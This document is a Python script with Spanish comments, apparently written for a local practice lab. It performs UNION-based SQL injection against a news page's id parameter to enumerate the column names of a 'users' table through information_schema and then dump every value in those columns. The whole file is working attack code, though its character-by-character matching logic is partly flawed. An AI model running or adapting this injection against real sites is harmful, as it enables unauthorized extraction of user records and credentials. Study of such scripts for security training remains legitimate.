# Lista para almacenar nombres de columnas exitosos
import string

import requests
from bs4 import BeautifulSoup

exitosos_list = []

# Caracteres incluyendo letras, números y algunos especiales (excluyendo '+')
characters = string.ascii_letters + string.digits + "!@#$%^&*()_-=[]{}|;':,.<>?/`~"

# Construimos la URL con el valor actual de id y posición
url_template = "http://localhost/news_blind.php?id=88 UNION SELECT 'null', 'null', column_name FROM information_schema.columns WHERE table_name = 'users' AND SUBSTRING(column_name, 1, {position}) = '{char}'"

# Iteramos sobre las posiciones
for position in range(1, len(characters) + 1):
    position_values = []  # Lista para almacenar los nombres de columnas exitosos en esta posición
    for char in characters:
        # Convertimos a minúsculas tanto el carácter actual como el resultado de la versión
        url = url_template.format(position=position, char=char.lower())
        try:
            # Realizamos la consulta a la URL
            response = requests.get(url)

            # Revisamos el código de respuesta
            if response.status_code == 200:
                # Analizamos el contenido HTML de la respuesta
                soup = BeautifulSoup(response.text, 'html.parser')

                # Buscamos la tabla en el HTML
                table = soup.find('table')

                # Verificamos si la tabla tiene al menos una fila
                if table and table.find('tr') and table.find('tr').find_next('tr'):
                    # Agregamos el carácter a la lista de nombres de columnas exitosos
                    position_values.append(char)

                    # Recorremos las filas de la tabla para obtener el resto de los nombres de columnas
                    for row in table.find_all('tr'):
                        for col in row.find_all('td'):
                            # Verificamos si el valor es distinto de null
                            if col.text != "null":
                                position_values.append(col.text)

            else:
                # Imprimimos un mensaje de error si la respuesta no es exitosa
                print(f"Posición {position}: ID {char} - Error: código de respuesta {response.status_code}")

        except Exception as e:
            # Manejamos cualquier excepción durante la ejecución
            print(f"Posición {position}: ID {char} - Error inesperado: {str(e)}")

    # Agregamos la lista de nombres de columnas exitosos para esta posición a la lista principal
    exitosos_list.append(position_values)

# Eliminar listas vacías
exitosos_list = [[value for value in values if len(value) > 1] for values in exitosos_list if values and any(len(value) > 1 for value in values)]

# Mostrar los nombres de columnas exitosos al final
print("Nombres de columnas exitosos:", exitosos_list)

# Iteramos sobre los nombres de columnas exitosos para obtener los valores de cada columna
for column_name in exitosos_list:
    # Solo procesamos si tenemos más de un elemento (el primer elemento es el carácter usado)
    if len(column_name) > 1:
        column_name_str = column_name[1]  # Obtenemos el nombre de la columna como string
        # Construimos una nueva URL para obtener los valores de la columna actual
        url_values_template = f"http://localhost/news_blind.php?id=88 UNION SELECT {column_name_str}, 'null', {column_name_str} FROM users"

        try:
            # Realizamos la consulta a la URL
            response_values = requests.get(url_values_template)

            # Revisamos el código de respuesta
            if response_values.status_code == 200:
                # Analizamos el contenido HTML de la respuesta
                soup_values = BeautifulSoup(response_values.text, 'html.parser')

                # Buscamos la tabla en el HTML
                table_values = soup_values.find('table')

                # Verificamos si la tabla tiene al menos una fila
                if table_values and table_values.find('tr') and table_values.find('tr').find_next('tr'):
                    # Mostramos los valores de la columna actual
                    print(f"Valores de la columna {column_name_str}:", end=" ")

                    # Recorremos las filas de la tabla para obtener los valores de la columna
                    for row_values in table_values.find_all('tr'):
                        for col_values in row_values.find_all('td'):
                            # Verificamos si el valor es distinto de null
                            if col_values.text != "null":
                                print(col_values.text, end=" ")
                    print()  # Imprimimos una nueva línea al final

            else:
                # Imprimimos un mensaje de error si la respuesta no es exitosa
                print(f"Error al obtener valores para la columna {column_name_str}: código de respuesta {response_values.status_code}")

        except Exception as e:
            # Manejamos cualquier excepción durante la ejecución
            print(f"Error al obtener valores para la columna {column_name_str}: {str(e)}")
